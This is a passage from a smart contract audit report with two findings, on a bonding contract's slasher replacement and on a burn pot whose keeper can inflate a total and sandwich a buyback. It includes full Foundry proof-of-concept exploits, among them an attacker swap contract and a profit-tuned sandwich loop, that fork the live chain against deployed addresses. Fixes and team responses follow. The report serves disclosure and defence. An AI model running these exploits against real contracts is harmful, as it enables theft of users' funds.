/// Stands in for the owner Safe running a MultiSendCallOnly batch: every call succeeds or the whole batch reverts.
contract OwnerSafeBatch {
    function run(ProviderBond bond, address newSlasher, uint256[] calldata cancelIds) external {
        if (newSlasher != address(0)) bond.setSlasher(newSlasher);
        for (uint256 i; i < cancelIds.length; i++) bond.cancelSlash(cancelIds[i]);
    }
}

contract ReplacedSlasherSlashesStillRunTest is Test {
    IERC20 constant AUT = IERC20(0xE83C85E1eaD16FCFe85401E2b337Fb4FB5B5cC96);
    address constant DEAD = 0x000000000000000000000000000000000000dEaD;

    function test_replacingTheSlasherLeavesItsSlashesLive() public {
        vm.createSelectFork(vm.envOr("ROBINHOOD_RPC_URL", string("https://rpc.mainnet.chain.robinhood.com")));

        //@test the bond as the README proposes it (20% max slash, 50% refund, 3-day window); the owner is a Safe
        OwnerSafeBatch safe = new OwnerSafeBatch();
        address thief = makeAddr("stolenSlasherKey");
        address newSlasher = makeAddr("newSlasher");
        ProviderBond bond = new ProviderBond(AUT, address(safe), thief, 100_000e18, 14 days, 3 days, 2_000, 5_000);

        //@test five honest creators bond 500,000 AUT each: 2,500,000 AUT in the contract
        address[5] memory creators;
        uint256[] memory ids = new uint256[](5);
        for (uint256 i; i < 5; i++) {
            creators[i] = makeAddr(string.concat("creator", vm.toString(i)));
            deal(address(AUT), creators[i], 500_000e18);
            vm.startPrank(creators[i]);
            AUT.approve(address(bond), 500_000e18);
            bond.deposit(500_000e18);
            vm.stopPrank();
        }

        //@test the thief opens the maximum slash (100,000 AUT) on every creator in one block, naming itself as payer
        for (uint256 i; i < 5; i++) {
            vm.prank(thief);
            ids[i] = bond.proposeSlash(creators[i], 100_000e18, thief, "fabricated");
        }
        uint256 deadBefore = AUT.balanceOf(DEAD);
        uint256 snap = vm.snapshotState();

        //@test A: an hour later the owner does what the docs offer as its control: it replaces the slasher
        vm.warp(block.timestamp + 1 hours);
        safe.run(bond, newSlasher, new uint256[](0));
        assertEq(bond.slasher(), newSlasher);

        //@test the replaced key's slashes are untouched; at the end of the window the thief runs every one itself
        vm.warp(block.timestamp + 3 days);
        for (uint256 i; i < 5; i++) {
            vm.prank(thief);
            bond.executeSlash(ids[i]);
        }

        //@test the thief takes 10% of all bonds (250,000 AUT), another 10% is burned, each creator keeps 400,000
        assertEq(AUT.balanceOf(thief), 250_000e18);
        assertEq(AUT.balanceOf(DEAD) - deadBefore, 250_000e18);
        (uint128 left,,) = bond.bonds(creators[0]);
        assertEq(left, 400_000e18);

        vm.revertToState(snap);

        //@test B: the owner queues "replace slasher + cancel all" as one Safe batch; the thief, still slasher
        //@test until it executes, cancels one slash and re-proposes it under a new id, so the batch reverts
        vm.warp(block.timestamp + 1 hours);
        vm.startPrank(thief);
        bond.cancelSlash(ids[0]);
        uint256 swapped = bond.proposeSlash(creators[0], 100_000e18, thief, "fabricated");
        vm.stopPrank();
        vm.expectRevert(ProviderBond.NoSlash.selector);
        safe.run(bond, newSlasher, ids);

        //@test what stops it: replace the slasher on its own first, then cancel every slash still open
        safe.run(bond, newSlasher, new uint256[](0));
        ids[0] = swapped;
        safe.run(bond, address(0), ids);

        //@test nothing is left to run: the thief gets nothing and every bond is whole
        vm.warp(block.timestamp + 3 days);
        for (uint256 i; i < 5; i++) {
            vm.expectRevert(ProviderBond.NoSlash.selector);
            bond.executeSlash(ids[i]);
            (uint128 amount,,) = bond.bonds(creators[i]);
            assertEq(amount, 500_000e18);
        }
        assertEq(AUT.balanceOf(thief), 0);
    }
}
```

Test run result:

```bash
$ forge test --match-path test/poc/ReplacedSlasherSlashesStillRun.t.sol -vv
Ran 1 test for test/poc/ReplacedSlasherSlashesStillRun.t.sol:ReplacedSlasherSlashesStillRunTest
[PASS] test_replacingTheSlasherLeavesItsSlashesLive() (gas: 6202168)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 29.76s (29.76s CPU time)
Ran 1 test suite in 29.77s (29.76s CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

## Recommendation

Tie each slash to a slasher epoch, so that `setSlasher`, or a new `voidOpenSlashes()`, revokes every open slash in one call:

```solidity
uint64 public slasherEpoch;
mapping(uint256 => uint64) public epochOf; // slash id => epoch it was proposed in (keeps the slashes() ABI)

function _liveSlash(address provider) internal view returns (uint256 id) {
    id = openSlashOf[provider];
    if (id != 0 && epochOf[id] != slasherEpoch) id = 0;
}

// proposeSlash: if (_liveSlash(provider) != 0) revert SlashOpen();  ...  epochOf[id] = slasherEpoch;
// withdraw:     uint256 id = _liveSlash(msg.sender);
// executeSlash: if (epochOf[id] != slasherEpoch) revert StaleSlash();
// cancelSlash:  anyone may also cancel a slash with epochOf[id] != slasherEpoch
// setSlasher:   emit SlashesVoided(++slasherEpoch);

function voidOpenSlashes() external onlyOwner {
    emit SlashesVoided(++slasherEpoch);
}

function activeSlashOf(address provider) external view returns (uint256) {
    return _liveSlash(provider);
}
```

The app should read `activeSlashOf` instead of `openSlashOf`.

## Team Response

Fixed.

Confirmed. The contract is deployed with nothing bonded (see L-01). `setSlasher` only swaps the address in v1.

Fixed in v2 as recommended, with the epoch kept outside the struct so the `slashes()` ABI is unchanged:

- `epochOf[id]` stores the slasher epoch each slash was proposed under (`ProviderBond.sol:199` in v2).
- `setSlasher` bumps `slasherEpoch` (`:269`), which voids every slash the replaced slasher opened and did not run, in the same call.
- `executeSlash` reverts with `StaleSlash` on a voided slash (`:216`), and anyone can clear one with `cancelSlash`.
- `voidOpenSlashes()` (owner only, `:277`) does the same without replacing the slasher. Both emit `SlashesVoided(newEpoch)`.
- `activeSlashOf` ignores voided slashes as well as expired ones, so a voided slash holds no withdrawal and doesn't block a new slash.

We ran the PoC's steps on v2. Scenario A: the thief gets 0, and every bond stays whole. Scenario B (the swapped id): `setSlasher` alone voids the swapped slash too (`test_extra_setSlasher_alone_beats_the_id_swap`).

v2 is live; the details are under L-01. The v2 slasher is a hardware wallet, `0x91516057fc1768326604F969935A98A67ED10c19`. On v2 we revoke a slasher with `setSlasher` alone, never batched, and the README says so. v1's slasher now points at `0x…dEaD`, so the v1 procedure (replace the slasher first, then cancel its open slashes in a separate transaction) is no longer needed. The site's slash list shows a slash that was open when the slasher was replaced as "Voided, can't run".

Status: fixed and deployed.

# [I-03] MirrorBurnPot lets a compromised keeper release the whole float into a sandwichable buyback, contradicting its stated worst case

## Severity

Informational

## Location

`MirrorBurnPot.sol#L20-L22`, `MirrorBurnPot.sol#L73-L83`, `BuybackBurner.sol#L92-L99`

## Summary

The pot's NatSpec and README say a compromised keeper *"can at worst burn the float early"* (`MirrorBurnPot.sol:20-21`, `README.md:97`). But the keeper itself supplies the Base total that caps `mirror`. So it can release the whole float in one call, into a buyback it can sandwich.

## Description

- **The cap trusts the keeper.** `mirror` caps `amount` at `burnBps` of a total the keeper supplies, and only checks that the total doesn't go down (`:73-83`).
- **The buyback has no limit.** `buyAndBurn` sets no on-chain size or price limit (`BuybackBurner.sol:92-99`).
- **The inflated total outlives the keeper.** Nothing lowers `paidElsewhere`. After a keeper rotation, the app (`max(DB, on-chain)`, `src/lib/burn.ts:347-349`) still sends every refill in full.

## Attack path

1. With the keeper key, call `mirror(float, 1e30)`. The whole float goes to the BuybackBurner.
2. Buy AUT, call `buyAndBurn(allUsdg, 1)`, then sell the AUT.

## Impact

The keeper's profit, net of gas, fees and capital (Robinhood Chain fork, 2026-11-26):

| Float | Keeper net profit | AUT burned: honest → sandwiched |
| --- | --- | --- |
| 100 USDG | None | 236.0k → 236.0k |
| 1,000 USDG | +0.016 ETH | 2.23M → 1.73M |
| 5,000 USDG | +1.52 ETH | 9.63M → 2.30M |

The float today is 2.05 USDG. The figures move with pool prices.

## Likelihood

Low. It needs the keeper key, and a float well above 100 USDG.

## Proof of concept

`contracts/robinhood/test/poc/KeeperProfitsFromMirrorFloat.t.sol` forks Robinhood Chain and uses the live pot, BuybackBurner and pools.

```bash
cd contracts/robinhood
forge test --match-path test/poc/KeeperProfitsFromMirrorFloat.t.sol -vv
```

| Step | Result |
| --- | --- |
| Honest total (10,000 USDC paid on Base) | Only 500 of a 1,000 USDG float may go out |
| Claimed total `1e30` | The whole float goes out in one call |
| After `setKeeper` | The total stays `1e30`, and the next refill goes out in full |

Full test file:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Test, Vm, console} from "forge-std/Test.sol";
import {IERC20, IPoolManager, IUnlockCallback, PoolKey, SwapParams} from "shared/Interfaces.sol";
import {BuybackBurner} from "../../src/BuybackBurner.sol";
import {MirrorBurnPot} from "../../src/MirrorBurnPot.sol";

/// The attacker's swap contract: buys and sells $AUTONOMO for ETH in the token's own pool.
contract AutTrader is IUnlockCallback {
    IPoolManager immutable pm;
    PoolKey key;
    uint160 constant MIN_PRICE = 4295128739 + 1;
    uint160 constant MAX_PRICE = 1461446703485210103287273052203988822378723970342 - 1;

    constructor(IPoolManager pm_, PoolKey memory key_) { pm = pm_; key = key_; }
    receive() external payable {}

    function buy(uint256 ethIn) external { pm.unlock(abi.encode(true, ethIn)); }
    function sell(uint256 autIn) external { pm.unlock(abi.encode(false, autIn)); }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(pm));
        (bool isBuy, uint256 amount) = abi.decode(data, (bool, uint256));
        int256 d = pm.swap(key, SwapParams(isBuy, -int256(amount), isBuy ? MIN_PRICE : MAX_PRICE), "");
        int128 eth = int128(d >> 128);
        int128 aut = int128(d);
        if (isBuy) {
            pm.settle{value: uint256(int256(-eth))}();
            pm.take(key.currency1, address(this), uint256(int256(aut)));
        } else {
            pm.sync(key.currency1);
            IERC20(key.currency1).transfer(address(pm), uint256(int256(-aut)));
            pm.settle();
            pm.take(address(0), address(this), uint256(int256(eth)));
        }
        return "";
    }
}

contract KeeperProfitsFromMirrorFloatTest is Test {
    MirrorBurnPot constant POT = MirrorBurnPot(0xa93d4029fd4D6BFe2a1E739f50B4d38e1D8e777A);
    BuybackBurner constant BB = BuybackBurner(0x4d0D18a0EcbA457a4A8DB093553EaDEC37D08464);
    IERC20 constant USDG = IERC20(0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168);
    IERC20 constant AUT = IERC20(0xE83C85E1eaD16FCFe85401E2b337Fb4FB5B5cC96);
    address constant DEAD = 0x000000000000000000000000000000000000dEaD;
    address constant USDG_SOURCE = 0x8366a39CC670B4001A1121B8F6A443A643e40951; // v4 PoolManager, holds USDG
    uint256 constant GAS_PRICE = 1 gwei; // ~50x Robinhood Chain's 0.02 gwei, to stay conservative
    uint256 constant CLAIMED_TOTAL = 1e30; // the stolen key's "Base total"
    uint256 constant TRUE_TOTAL = 10_000e6; // what Base really paid, for the comparison

    struct Run {
        uint256 float; // USDG the treasury put in the pot
        uint256 usdgIn; // USDG the buyback swaps
        uint256 mirrorGas;
        uint256 floatEth; // ETH value of that USDG, from the honest buyback
        uint256 honestBurn;
        int256 bestNet; // keeper's ETH after gas, fees and capital
        uint256 bestFront;
        uint256 bestBurn;
    }

    address keeper;

    function test_keeperTurnsTheMirrorFloatIntoProfit() public {
        vm.createSelectFork(vm.envOr("ROBINHOOD_RPC_URL", string("https://rpc.mainnet.chain.robinhood.com")));
        keeper = BB.keeper();
        console.log("pot float today (USDG units):", USDG.balanceOf(address(POT)));

        //@test the cap works for an honest total: with 10,000 USDC paid on Base, 500 may go out, not 1,000
        vm.prank(USDG_SOURCE);
        USDG.transfer(address(POT), 1_000e6);
        vm.expectRevert(abi.encodeWithSelector(MirrorBurnPot.MoreThanOwed.selector, 500e6, 1_000e6));
        vm.prank(keeper);
        POT.mirror(1_000e6, TRUE_TOTAL);
        vm.prank(address(POT));
        USDG.transfer(USDG_SOURCE, 1_000e6);

        uint256 start = vm.snapshotState();
        uint256[3] memory floats = [uint256(100e6), 1_000e6, 5_000e6];
        for (uint256 k; k < 3; k++) {
            vm.revertToState(start);
            Run memory r;
            r.float = floats[k];

            //@test the treasury refills the pot with a float
            vm.prank(USDG_SOURCE);
            USDG.transfer(address(POT), r.float);

            //@test stolen keeper key: claim a huge Base total so the whole float is "owed", and send all of it
            {
                uint256 wholeFloat = USDG.balanceOf(address(POT));
                uint256 g = gasleft();
                vm.prank(keeper);
                POT.mirror(wholeFloat, CLAIMED_TOTAL);
                r.mirrorGas = g - gasleft() + 21_000;
            }
            assertEq(USDG.balanceOf(address(POT)), 0);
            r.usdgIn = USDG.balanceOf(address(BB));

            //@test honest baseline: the same buyback on the same pool state, nobody trading around it
            {
                uint256 beforeHonest = vm.snapshotState();
                vm.recordLogs();
                uint256 dead0 = AUT.balanceOf(DEAD);
                vm.prank(keeper);
                BB.buyAndBurn(r.usdgIn, 1);
                r.honestBurn = AUT.balanceOf(DEAD) - dead0;
                Vm.Log[] memory logs = vm.getRecordedLogs();
                (, r.floatEth,) = abi.decode(logs[logs.length - 1].data, (uint256, uint256, uint256)); // BoughtAndBurned
                vm.revertToState(beforeHonest);
            }

            //@test attack: front-run buy, the keeper's buyback with minOut = 1, back-run sell; best size on a 10% grid
            r.bestNet = type(int256).min;
            for (uint256 front = 0.001 ether; front <= 30 ether; front = front * 11 / 10) {
                uint256 beforeAttack = vm.snapshotState();
                uint256 g0 = gasleft();
                AutTrader trader = new AutTrader(BB.poolManager(), BB.autonomoPoolKey());
                vm.deal(address(trader), front);
                trader.buy(front);
                uint256 dead1 = AUT.balanceOf(DEAD);
                vm.prank(keeper);
                BB.buyAndBurn(r.usdgIn, 1);
                uint256 burn = AUT.balanceOf(DEAD) - dead1;
                trader.sell(AUT.balanceOf(address(trader)));
                uint256 gasCost = (g0 - gasleft() + 4 * 21_000 + r.mirrorGas) * GAS_PRICE; // deploy, buy, buyback, sell, mirror
                int256 net = int256(address(trader).balance) - int256(front) - int256(gasCost); // capital back, fees inside
                if (net > r.bestNet) (r.bestNet, r.bestFront, r.bestBurn) = (net, front, burn);
                vm.revertToState(beforeAttack);
            }

            console.log("--- float (USDG units):", r.float);
            console.log("    honest AUT burned:    ", r.honestBurn);
            console.log("    sandwiched AUT burned:", r.bestBurn);
            console.log("    best front-run (wei): ", r.bestFront);
            console.log("    keeper net (wei), after gas:");
            console.logInt(r.bestNet);
            if (r.bestNet > 0) console.log("    net, bps of the float's ETH value:", uint256(r.bestNet) * 10_000 / r.floatEth);

            if (r.float == 100e6) {
                //@test at the app's 100 USDG cap no front-run pays once gas and fees are counted
                assertLe(r.bestNet, 0);
            } else {
                //@test at 1,000 and 5,000 USDG the keeper keeps ETH after gas, fees and its capital, and less AUT is burned
                assertGt(r.bestNet, 0);
                assertLt(r.bestBurn, r.honestBurn);
            }
        }

        //@test the team rotates the keeper: the pot follows the BuybackBurner, but the inflated total stays
        address newKeeper = makeAddr("newKeeper");
        vm.prank(BB.owner());
        BB.setKeeper(newKeeper);
        assertEq(POT.keeper(), newKeeper);
        assertEq(POT.paidElsewhere(), CLAIMED_TOTAL);

        //@test the honest keeper can't put the true total back: the record never goes down
        vm.expectRevert(abi.encodeWithSelector(MirrorBurnPot.TotalWentDown.selector, CLAIMED_TOTAL, TRUE_TOTAL));
        vm.prank(newKeeper);
        POT.mirror(1, TRUE_TOTAL);

        //@test so the app's own rule (send = min(owed for max(db, chain), held)) sends a new refill in full, though nothing is owed
        vm.prank(USDG_SOURCE);
        USDG.transfer(address(POT), 100e6);
        uint256 total = TRUE_TOTAL > POT.paidElsewhere() ? TRUE_TOTAL : POT.paidElsewhere();
        uint256 held = USDG.balanceOf(address(POT));
        uint256 send = POT.owedFor(total) < held ? POT.owedFor(total) : held;
        assertEq(POT.owedFor(TRUE_TOTAL), 0);
        assertEq(send, held);
        vm.prank(newKeeper);
        POT.mirror(send, total);
        assertEq(USDG.balanceOf(address(POT)), 0);
    }
}
```

Test run result:

```bash
$ forge test --match-path test/poc/KeeperProfitsFromMirrorFloat.t.sol -vv
Ran 1 test for test/poc/KeeperProfitsFromMirrorFloat.t.sol:KeeperProfitsFromMirrorFloatTest
[PASS] test_keeperTurnsTheMirrorFloatIntoProfit() (gas: 439398796)
Logs:
  pot float today (USDG units): 2052995
  --- float (USDG units): 100000000
      honest AUT burned:     235995499007228535554929
      sandwiched AUT burned: 235963176592006892985858
      best front-run (wei):  1000000000000000
      keeper net (wei), after gas:
  -1611187449458337
  --- float (USDG units): 1000000000
      honest AUT burned:     2234361427041640524052727
      sandwiched AUT burned: 1725845093698541613375247
      best front-run (wei):  2048400214585463691
      keeper net (wei), after gas:
  16383425993307476
      net, bps of the float's ETH value: 275
  --- float (USDG units): 5000000000
      honest AUT burned:     9626992702049982981247547
      sandwiched AUT burned: 2300732180557769667468025
      best front-run (wei):  16674540931184928925
      keeper net (wei), after gas:
  1523047424576849685
      net, bps of the float's ETH value: 5150
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 28.25s (28.24s CPU time)
Ran 1 test suite in 28.25s (28.25s CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

## Recommendation

Correct the NatSpec and README, and keep the float close to what is owed. In a new pot, limit how fast the total can rise, across all calls:

```solidity
uint256 public maxRate;              // most the total may rise per second; owner-set, with headroom over Base volume
uint256 public immutable maxBurst;   // most it may rise at once
uint256 public lastRaiseAt;          // set in the constructor

uint256 rise = paidElsewhere_ - paidElsewhere;
if (rise > 0) {
    uint256 allowed = (block.timestamp - lastRaiseAt) * maxRate;
    if (allowed > maxBurst) allowed = maxBurst;
    if (rise > allowed) revert TotalJumped(allowed, rise);
    lastRaiseAt = block.timestamp;
}
```

The app should then state `min(DB total, on-chain total + allowance)`, so its daily call never reverts.

## Team Response

Acknowledged.

Confirmed. The cap rests on a total the keeper states, so "at worst burn the float early" understates what a stolen keeper key can do when combined with the keeper-set minimum in `buyAndBurn`. We agree with Informational. The pot is deployed and can't change. We'll correct the README now and the NatSpec in the next pot.

We're also changing the app now, without waiting for a new pot:

- The app stops using `max(DB, on-chain)`. It states the DB total. If the on-chain total is ever above it, `mirror` reverts, and the app stops and alerts us instead of sending refills. This closes the "inflated total outlives the keeper" path.
- The float stays at or below 100 USDG, refilled as owed. The reported figures show no profit at that size, and it holds 2.05 USDG today.
- Each `buyAndBurn` gets a real `minOut`, taken from a fresh quote minus a small slippage, not 1. That also protects honest buybacks from third-party sandwiches.

If the keeper key were ever compromised, our procedure is `setKeeper` on its own first, then `withdraw(float)`, then a new pot rather than keeping one with an inflated total. Never batched. If Base volume grows enough to need a larger float, the new pot will rate-limit the total as recommended, and the app will state `min(DB total, on-chain total + allowance)`.

Status: acknowledged. The app and wording fixes are live (`9a5c980`, `6c66888c59`); the rate limit comes in the next pot.
